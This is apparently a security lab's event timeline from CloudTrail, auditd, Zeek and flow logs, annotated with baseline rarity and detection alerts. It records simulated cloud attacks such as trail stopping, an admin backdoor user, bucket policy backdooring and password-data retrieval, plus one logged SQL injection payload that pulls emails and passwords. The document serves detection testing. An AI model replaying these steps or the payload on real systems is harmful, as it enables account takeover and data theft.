| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeResourcePolicies | logs | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetDetector | detectorId=b25fab7bd22d45afa5dc17f4977b708b | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetInstanceProfile | iam | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-nightly-stop | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies ×4 | roleName=lab-server | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-nightly-stop | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=lab-server | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-server | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=lab-wazuh | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-server | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSubnets ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeNetworkInterfaces | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeVpcEndpoints | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSubnets ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×3 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketOwnershipControls | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSubnets | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetBucketPublicAccessBlock | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:DescribeTrails | cloudtrail | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetTrailStatus | name=arn:aws:cloudtrail:us-west-2:123456789012:trail/lab-trail | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:ListTags | cloudtrail | never seen in baseline |
| 05:13:48 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-wazuh | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribePrefixLists | ec2 | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 05:13:49 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 05:13:50 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×3 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×3 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×3 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:13:51 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress ×2 | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress ×2 | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:13:54 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress ×2 | ec2 | rare alert 80202 level 3; never seen in baseline |
| 05:14:03 | lab-app | auditd |  | exec:fwupdmgr | /usr/bin/fwupdmgr refresh | seen 3x in 4h of baseline |
| 05:14:04 | lab-app | auditd | lab-app/root | exec:kmod | /sbin/modprobe -abq sd_mod | seen 1x in 4h of baseline |
| 05:14:04 | lab-app | auditd |  | audit_bpf:? |  | seen 8x in 4h of baseline |
| 05:14:04 | lab-app | auditd | lab-app/root | exec:fwupd | /usr/libexec/fwupd/fwupd | seen 1x in 4h of baseline |
| 05:14:04 | lab-app | auditd | lab-app/root | exec:probe-bcache | /usr/lib/udev/probe-bcache -o udev /dev/nvme0n1p14 | seen 1x in 4h of baseline |
| 05:14:09 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:14:13 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 05:14:16 | aws | cloudtrail | sso:alice | aws:GetBucketTagging (NoSuchTagSet) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:16 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | rare alert 80202 level 3; never seen in baseline |
| 05:14:16 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | rare alert 80202 level 3; never seen in baseline |
| 05:14:16 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | rare alert 80202 level 3; never seen in baseline |
| 05:14:16 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | rare alert 80202 level 3; never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle (NoSuchLifecycleConfiguration) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:GetBucketTagging | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | never seen in baseline |
| 05:14:17 | aws | cloudtrail | sso:alice | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | rare alert 80202 level 3; never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:CreateTrail | name=stratus-red-team-ct-stop-b77f6d50-trail | never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:StartLogging | name=stratus-red-team-ct-stop-b77f6d50-trail | never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:DescribeTrails | cloudtrail | never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:GetTrailStatus | name=stratus-red-team-ct-stop-b77f6d50-trail | never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:GetEventSelectors | trailName=stratus-red-team-ct-stop-b77f6d50-trail | never seen in baseline |
| 05:14:18 | aws | cloudtrail | sso:alice | aws:ListTags | cloudtrail | never seen in baseline |
| 05:14:20 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:14:20 | aws | cloudtrail | sso:alice | aws:StopLogging ×2 | name=stratus-red-team-ct-stop-b77f6d50-trail | alert 100110 level 12; never seen in baseline |
| 05:15:01 | lab-app | auditd | lab-app/root | audit_syscall:cron ×2 | cron | seen 15x in 4h of baseline |
| 05:15:22 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes ×2 | ec2 | never seen in baseline |
| 05:15:24 | aws | cloudtrail | sso:alice | aws:AttachUserPolicy | userName=malicious-iam-user policyArn=arn:aws:iam::aws:policy/AdministratorAccess | alert 100112 level 13; never seen in baseline |
| 05:15:24 | aws | cloudtrail | sso:alice | aws:CreateUser ×2 | userName=malicious-iam-user | alert 100111 level 10; never seen in baseline |
| 05:15:24 | aws | cloudtrail | sso:alice | aws:CreateAccessKey | userName=malicious-iam-user | alert 100111 level 10; never seen in baseline |
| 05:16:26 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:16:29 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 05:16:32 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-bdbp-4f8ac96c | rare alert 80202 level 3; never seen in baseline |
| 05:16:32 | aws | cloudtrail | sso:alice | aws:GetBucketTagging (NoSuchTagSet) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:32 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-bdbp-4f8ac96c | rare alert 80202 level 3; never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy (NoSuchBucketPolicy) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle (NoSuchLifecycleConfiguration) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-bdbp-4f8ac96c | rare alert 80202 level 3; never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:33 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-bdbp-4f8ac96c | rare alert 80202 level 3; never seen in baseline |
| 05:16:34 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:34 | aws | cloudtrail | sso:alice | aws:GetBucketTagging | bucketName=stratus-red-team-bdbp-4f8ac96c | never seen in baseline |
| 05:16:35 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:16:36 | aws | cloudtrail | sso:alice | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-bdbp-4f8ac96c | alert 100113 level 10; never seen in baseline |
| 05:17:01 | lab-app | auditd | lab-app/root | exec:run-parts | run-parts --report /etc/cron.hourly | seen 4x in 4h of baseline |
| 05:17:01 | lab-data | auditd | lab-data/root | exec:run-parts | run-parts --report /etc/cron.hourly | seen 4x in 4h of baseline |
| 05:17:37 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:17:40 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:CreateRole | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | rare alert 80202 level 3; never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:CreateRole | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | rare alert 80202 level 3; never seen in baseline |
| 05:17:43 | aws | cloudtrail | sso:alice | aws:PutRolePolicy ×2 | roleName=stratus-red-team-ec2-get-pwd-7fd86122-role | rare alert 80202 level 3; never seen in baseline |
| 05:17:45 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 05:17:46 | aws | cloudtrail | sso:alice | aws:AssumeRole (AccessDenied) ×4 | sts | never seen in baseline |
| 05:17:59 | aws | cloudtrail | sso:alice | aws:AssumeRole ×2 | sts | never seen in baseline |
| 05:18:00 | aws | cloudtrail | role:stratus-red-team-ec2-get-pwd-7fd86122-role | aws:GetPasswordData (Client.UnauthorizedOperation) ×59 | instanceId=i-p5xubji22xciwxj3 | alert 100115 level 10; never seen in baseline |
| 05:19:04 | lab-app | cloudtrail | role:lab-server | aws:GetCallerIdentity | sts | never seen in baseline |
| 05:19:04 | lab-app | auditd |  | audit_bpf:? |  | seen 8x in 4h of baseline |
| 05:19:05 | lab-app | cloudtrail | role:lab-server | aws:ListBuckets (AccessDenied) ×2 | s3 | rare alert 100116 level 3; never seen in baseline |
| 05:19:06 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 05:19:07 | lab-app | cloudtrail | role:lab-server | aws:GetAccountSummary (AccessDenied) ×2 | iam | rare alert 100116 level 3; never seen in baseline |
| 05:19:08 | lab-app | cloudtrail | role:lab-server | aws:ListRoles (AccessDenied) | iam | rare alert 100116 level 3; never seen in baseline |
| 05:19:09 | lab-app | cloudtrail | role:lab-server | aws:ListUsers (AccessDenied) | iam | alert 100117 level 10; never seen in baseline |
| 05:19:10 | lab-app | cloudtrail | role:lab-server | aws:GetAccountAuthorizationDetails (AccessDenied) | iam | rare alert 100116 level 3; never seen in baseline |
| 05:19:11 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 05:19:12 | lab-app | cloudtrail | role:lab-server | aws:DescribeSnapshots (Client.UnauthorizedOperation) ×2 | ec2 | rare alert 100116 level 3; never seen in baseline |
| 05:19:13 | lab-app | cloudtrail | role:lab-server | aws:DescribeTrails (AccessDenied) ×2 | cloudtrail | rare alert 100116 level 3; never seen in baseline |
| 05:19:13 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 05:19:14 | lab-app | cloudtrail | role:lab-server | aws:ListDetectors (AccessDenied) ×2 | guardduty | rare alert 100116 level 3; never seen in baseline |
| 05:20:24 | lab-app | cloudtrail | role:lab-server | aws:GetCallerIdentity | sts | never seen in baseline |
| 05:20:24 | lab-app | cloudtrail | role:lab-server | aws:DescribeInstances (Client.UnauthorizedOperation) ×2 | ec2 | rare alert 100116 level 3; never seen in baseline |
| 05:20:30 | lab-app | auth |  | useradd ×3 | Dec 17 05:20:30 ip-10-20-10-16 useradd[8600]: new group: name=deploy, GID=1001 | alert 5901 level 8 |
| 05:20:30 | lab-app | auth | lab-app/deploy | pam:other | Dec 17 05:20:30 ip-10-20-10-16 chpasswd[8609]: pam_unix(chpasswd:chauthtok): password changed for deploy | rare alert 5555 level 3 |
| 05:20:30 | lab-app | auditd |  | audit_add_group:useradd" |  | never seen in baseline |
| 05:20:30 | lab-app | auditd |  | audit_add_user:useradd" ×2 |  | never seen in baseline |
| 05:20:30 | lab-app | auditd |  | audit_user_chauthtok:chpasswd" |  | never seen in baseline |
| 05:20:35 | lab-data | auditd | lab-data/root | exec:ss | ss | never seen in baseline |
| 05:20:35 | lab-data | auditd | lab-data/root | exec:grep | grep | seen 3x in 4h of baseline |
| 05:20:35 | lab-data | auditd |  | exec:ss | ss -ltn | never seen in baseline |
| 05:20:35 | lab-data | auditd |  | exec:grep | grep -q :8080 | seen 3x in 4h of baseline |
| 05:22:51 | lab-app | web |  | http:GET ×4 | /rest/products/search?q=%27 -> 200 | rare alert 31164 level 6; never seen in baseline |
| 05:22:51 | lab-app | zeek_conn |  | conn:http ×3 | 10.20.10.16:3000 sent=105B | never seen in baseline |
| 05:23:11 | lab-data | auditd | lab-data/root | exec:curl | curl | never seen in baseline |
| 05:23:11 | lab-data | auditd |  | exec:python3 | python3 -c | never seen in baseline |
| 05:23:11 | lab-data | auditd |  | exec:curl | curl -s -H -d http://10.20.10.16:3000/rest/user/login | never seen in baseline |
| 05:23:11 | lab-app | zeek_conn |  | conn:http | 10.20.10.16:3000 sent=184B | never seen in baseline |
| 05:23:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (425 bytes) | never seen in baseline |
| 05:23:15 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:44332/6 (634 bytes) | never seen in baseline |
| 05:23:18 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (504 bytes) | never seen in baseline |
| 05:23:18 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:44332/6 (634 bytes) | never seen in baseline |
| 05:23:18 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (425 bytes) | never seen in baseline |
| 05:23:18 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:44340/6 (1536 bytes) | never seen in baseline |
| 05:23:18 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 05:23:18 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:44344/6 (1568 bytes) | never seen in baseline |
| 05:23:18 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 05:23:31 | lab-app | web |  | http:GET | /rest/products/search?q=qwert%27%29%29+UNION+SELECT+id%2cemail%2cpassword%2c%274%27%2c%275%27%2c%276%27%2c%277%27%2c%278 | alert 31103 level 7; never seen in baseline |
| 05:23:31 | lab-data | auditd | lab-data/root | exec:curl | curl | never seen in baseline |
| 05:23:31 | lab-app | zeek_conn |  | conn:http | 10.20.10.16:3000 sent=224B | never seen in baseline |
| 05:23:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 05:23:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:44344/6 (1568 bytes) | never seen in baseline |
| 05:23:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 05:23:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:44340/6 (1536 bytes) | never seen in baseline |
| 05:23:35 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 05:23:35 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39660/6 (1724 bytes) | never seen in baseline |
| 05:24:02 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (504 bytes) | never seen in baseline |
| 05:24:02 | lab-data | vpcflow |  | flow:ACCEPT ×3 | 10.20.20.138:59480/6 (1390 bytes) | never seen in baseline |
| 05:24:23 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (544 bytes) | never seen in baseline |
| 05:24:23 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33550/6 (2435 bytes) | never seen in baseline |
| 05:24:23 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (1843 bytes) | never seen in baseline |
| 05:24:32 | lab-app | auth | lab-app/deploy | pam:sshd:authentication_failure ×8 | Dec 17 05:24:32 ip-10-20-10-16 sshd[8640]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | rare alert 5503 level 5 |
| 05:24:32 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=1155B | never seen in baseline |
| 05:24:32 | lab-app | auditd | lab-app/root | exec:sshd ×3 | /usr/sbin/sshd -t | never seen in baseline |
| 05:24:32 | lab-app | auditd |  | audit_user_err:sshd" |  | never seen in baseline |
| 05:24:32 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.10.16:22 sent=1355B | never seen in baseline |
| 05:24:32 | lab-app | auditd | lab-app/root | exec:sshd ×2 | sshd | never seen in baseline |
